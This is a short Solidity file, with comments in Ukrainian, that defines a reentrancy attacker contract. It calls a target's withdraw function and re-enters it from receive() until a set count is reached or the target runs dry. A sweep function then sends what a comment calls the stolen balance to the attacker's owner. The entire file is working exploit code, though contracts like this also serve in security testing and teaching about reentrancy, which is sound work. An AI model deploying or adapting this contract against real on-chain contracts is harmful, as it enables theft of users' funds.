// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IWithdraw {
    function withdraw() external;
}

/// @title Контракт-атакувальник: отримавши виплату, повторно входить у withdraw з receive
contract ReentrancyAttacker {
    IWithdraw public immutable target;
    address public immutable owner;
    uint256 public reentries;
    uint256 public maxReentries;

    constructor(IWithdraw target_) {
        target = target_;
        owner = msg.sender;
    }

    /// @notice Запуск атаки: перший withdraw, далі повтори з receive
    function attack(uint256 maxReentries_) external {
        maxReentries = maxReentries_;
        target.withdraw();
    }

    receive() external payable {
        if (reentries < maxReentries && address(target).balance >= msg.value) {
            reentries += 1;
            target.withdraw();
        }
    }

    /// @notice Виведення викраденого власнику атакувальника
    function sweep() external {
        payable(owner).transfer(address(this).balance);
    }
}
